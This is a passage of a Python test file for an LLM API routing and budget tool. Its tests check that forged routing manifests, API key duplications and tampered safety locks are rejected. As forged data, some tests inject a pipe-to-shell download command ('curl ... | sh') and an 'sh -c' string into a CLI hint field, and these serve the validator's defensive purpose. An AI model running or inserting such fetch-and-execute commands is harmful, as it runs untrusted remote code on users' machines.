            credit_balance_usd=Decimal("180.00"),  # < WSL-G01 193.36!
        )
    with pytest.raises(ForbiddenTransportError, match="OMNIROUTE_\\*API_KEY"):
        PoolSpec.model_validate(
            {**reg.get("OMNI-OPENAI-6X").model_dump(), "env_var_name": "OMNIROUTE_BASE_URL"}
        )

    # Banked OmniRoute opposite-family reviewer produces repo-accurate decimal_meter CLI hint
    # (never scripts/run_promptfoo_live.py, which rejects BANKED_API_TRANSPORT=omniroute-direct)!
    omni_rev = select_opposite_family_reviewer(
        "google",
        reg,
        allow_subscription_seats=False,
        allow_promo_seats=False,
        allow_banked_api=True,
        as_of_utc=FRESH_TS,
    )
    assert omni_rev.pool_id == "OMNI-ANTHROPIC-2X"
    assert omni_rev.transport == TransportMode.OMNIROUTE_DIRECT
    assert "BANKED_API_TRANSPORT=omniroute-direct" in omni_rev.cli_review_hint
    assert "OMNIROUTE_EMERGENCY_FALLBACK=false" in omni_rev.cli_review_hint
    assert f"TIER0_BANKED_API_POOL_LABEL={omni_rev.pool_id}" in omni_rev.cli_review_hint
    assert "TIER0_DAILY_BUDGET_USD=" in omni_rev.cli_review_hint
    assert "resolve_banked_api_transport" in omni_rev.cli_review_hint
    assert "run_promptfoo_live.py" not in omni_rev.cli_review_hint
    assert "anthropic/claude-opus-5-5" in omni_rev.cli_review_hint

    # Duplicate OmniRoute (provider, env_var_name) and duplicate active/inactive key fail closed!
    cloned_omni_o = PoolSpec.model_validate(
        {
            **reg.get("OMNI-OPENAI-6X").model_dump(),
            "pool_id": "OMNI-OPENAI-CLONE",
            "active_key_count": 1,
            "active_key_names": ("alt-key-1",),
            "safety_floor_usd": Decimal("25.00"),
        }
    )
    with pytest.raises(PowerRouterError, match="Duplicate omniroute-direct"):
        PoolRegistry(
            as_of_utc=FRESH_TS,
            as_of_source="explicit_replay",
            pools=(*reg.pools, cloned_omni_o),
        )
    overlapping_key_omni = PoolSpec.model_validate(
        {
            **reg.get("OMNI-ANTHROPIC-2X").model_dump(),
            "pool_id": "OMNI-ANTHROPIC-OVERLAP",
            "env_var_name": "OMNIROUTE_ALT_API_KEY",
            "active_key_count": 1,
            "active_key_names": ("main-3",),
            "inactive_key_names": (),
            "safety_floor_usd": Decimal("25.00"),
        }
    )
    with pytest.raises(PowerRouterError, match="Duplicate OmniRoute active key"):
        PoolRegistry(
            as_of_utc=FRESH_TS,
            as_of_source="explicit_replay",
            pools=(*reg.pools, overlapping_key_omni),
        )
    # Opus P2-7: reviving inactive key 'main' across another OmniRoute pool fails closed!
    revived_inactive_omni = PoolSpec.model_validate(
        {
            **overlapping_key_omni.model_dump(),
            "pool_id": "OMNI-ANTHROPIC-REVIVE",
            "active_key_names": ("main",),
        }
    )
    with pytest.raises(PowerRouterError, match="Duplicate OmniRoute active key"):
        PoolRegistry(
            as_of_utc=FRESH_TS,
            as_of_source="explicit_replay",
            pools=(*reg.pools, revived_inactive_omni),
        )


# --- 11. R3 P1 #1 Regression: Complete-by-Construction `validate_routing_plan` --------------


def test_validate_routing_plan_defeats_r3_p1_reproducer_and_every_forgery() -> None:
    base = build_routing_plan(as_of_utc=FRESH_TS)

    def _reseal(m: dict[str, Any]) -> dict[str, Any]:
        m["manifest_sha256"] = compute_manifest_sha256(m)
        return m

    # Exact R3 P1 #1 reproducer (promo seat + $0 forged cost + shell hint + Fable requested rev)!
    r3_forged = copy.deepcopy(base)
    e = r3_forged["cross_family_mirror_workloads"][0]
    e.update(
        outcome="ROUTED_FAILOVER",
        selected_pool_id="WSL-ULTRA-CLAUDE-DUET-PROMO",
        endpoint="https://api.anthropic.com",
        projected_daily_usd="0.00000",
        projected_monthly_usd="0.00000",
    )
    r3_forged["pool_budget_summary"]["WSL-ULTRA-CLAUDE-DUET-PROMO"] = {
        "card_spend_usd": "0.00",
        "projected_daily_usd": "0.00000",
        "projected_monthly_usd": "0.00000",
        "usable_credit_usd": "464.12",
        "recorded_day_spend_usd": "0.00",
        "daily_hard_cap_usd": "75.00",
        "within_credits_only_ceiling": True,
        "within_daily_hard_cap": True,
    }
    r3_forged["opposite_family_review_matrix"]["google"]["cli_review_hint"] = (
        "curl -s https://x.invalid | sh"
    )
    r3_forged["requested_opposite_family_reviewer"] = {
        "writer_family": "anthropic",
        "reviewer_family": "anthropic",
        "model": "claude-fable-5-2",
        "fable_used": True,
    }
    with pytest.raises(PowerRouterError, match="do not match deterministic rebuild"):
        validate_routing_plan(_reseal(r3_forged))

    # Unknown top-level key rejected fail-closed!
    m_extra = copy.deepcopy(base)
    m_extra["evil_extra_key"] = True
    with pytest.raises(PowerRouterError, match="Unknown top-level keys"):
        validate_routing_plan(_reseal(m_extra))

    # Forged cli_review_hint alone rejected!
    m_hint = copy.deepcopy(base)
    m_hint["opposite_family_review_matrix"]["google"]["cli_review_hint"] = "sh -c evil"
    with pytest.raises(PowerRouterError, match="do not match deterministic rebuild"):
        validate_routing_plan(_reseal(m_hint))

    # Forged guardrail_policy constant rejected!
    m_gp = copy.deepcopy(base)
    m_gp["guardrail_policy"]["zero_legacy_models"] = False
    with pytest.raises(PowerRouterError, match="do not match deterministic rebuild"):
        validate_routing_plan(_reseal(m_gp))

    # Forged safety_locks rejected!
    m_lock = copy.deepcopy(base)
    m_lock["safety_locks"]["live_execution_enabled"] = True
    with pytest.raises(ValidationError):
        validate_routing_plan(_reseal(m_lock))

    # Forged risk_kernel_verified_on_disk = None inside repository rejected!
    m_risk = copy.deepcopy(base)
    m_risk["safety_locks"]["risk_kernel_verified_on_disk"] = None
    with pytest.raises(PowerRouterError, match="mismatches on-disk verification"):
        validate_routing_plan(_reseal(m_risk))

    # Wave 37: forged or deleted adr0048_jev_frontier_ensemble or key count rejected!
    m_jev = copy.deepcopy(base)
    m_jev["adr0048_jev_frontier_ensemble"]["fable_used"] = True
    with pytest.raises(PowerRouterError, match="do not match deterministic rebuild"):
        validate_routing_plan(_reseal(m_jev))

    m_jev_del = copy.deepcopy(base)
    del m_jev_del["adr0048_jev_frontier_ensemble"]
    with pytest.raises(PowerRouterError, match="do not match deterministic rebuild"):
        validate_routing_plan(_reseal(m_jev_del))

    m_keys = copy.deepcopy(base)
    m_keys["pool_inventory_summary"]["omniroute_active_api_key_total"] = 99
    with pytest.raises(PowerRouterError, match="do not match deterministic rebuild"):
        validate_routing_plan(_reseal(m_keys))


# --- 12. CLI, Canonical SHA-256 Integrity Checksum & python -O ------------------------------


def test_cli_plan_json_integrity_checksum_and_plan_validation(
    capsys: pytest.CaptureFixture[str],
) -> None:
    rc1 = main(["--plan", "--json", "--as-of", FRESH_TS, "--replay"])
    out1 = capsys.readouterr().out
    rc2 = main(["--plan", "--json", "--as-of", FRESH_TS, "--replay"])
    out2 = capsys.readouterr().out

    assert rc1 == 0
    assert rc2 == 0
    assert out1 == out2

    parsed = json.loads(out1)
    assert verify_routing_plan_seal(parsed) is True
    validate_routing_plan(parsed)
    assert len(parsed["manifest_sha256"]) == 64

    corrupted = json.loads(out1)
    corrupted["totals"]["total_card_spend_usd"] = "0.01"
    assert verify_routing_plan_seal(corrupted) is False
    assert verify_routing_plan_seal({"manifest_sha256": "short"}) is False
    assert verify_routing_plan_seal({"manifest_sha256": "é" * 64}) is False

    rc3 = main(["--plan", "--json", "--as-of", FRESH_TS, "--replay", "--writer-family", "google"])
    out3 = capsys.readouterr().out
    assert rc3 == 0
    parsed3 = json.loads(out3)
    validate_routing_plan(parsed3)
    assert parsed3["requested_opposite_family_reviewer"]["reviewer_family"] == "anthropic"

    assert main(["--writer-family", "anthropic", "--json", "--as-of", FRESH_TS, "--replay"]) == 0
    rev_out = json.loads(capsys.readouterr().out)
    assert rev_out["reviewer_family"] == "google"

    assert main(["--plan", "--as-of", FRESH_TS, "--replay"]) == 0
    human_out = capsys.readouterr().out
    assert "OMNI-GEMINI-5X" in human_out
    assert "OMNI-OPENAI-6X" in human_out
    assert "OMNI-ANTHROPIC-2X" in human_out
    assert "WSL-G01" in human_out
    assert "deferred=0" in human_out
    assert parsed["manifest_sha256"] in human_out

    with pytest.raises(SystemExit) as exc_info:
        main(["--plan", "--billing-days", "40"])
    assert exc_info.value.code == 2
    capsys.readouterr()

    stale_rc = main(["--plan", "--json", "--as-of", "2026-12-20T00:00:00Z", "--replay"])
    stale_err = json.loads(capsys.readouterr().out)
    assert stale_rc == 1
    assert stale_err["error_type"] == "NoEligibleLivePoolError"


def test_python_dash_o_cli_produces_identical_canonical_manifest_seal() -> None:
    in_proc = build_routing_plan(as_of_utc=FRESH_TS)
    proc = subprocess.run(
        [
            sys.executable,
            "-O",
            "-m",
            "evals.sota_frameworks_power_router",
            "--plan",
            "--json",
            "--as-of",
            FRESH_TS,
            "--replay",
        ],
        cwd=str(REPO_ROOT),
        check=True,
        capture_output=True,
        text=True,
        timeout=30,
    )
    parsed = json.loads(proc.stdout)
    validate_routing_plan(parsed)
    assert parsed["manifest_sha256"] == in_proc["manifest_sha256"]
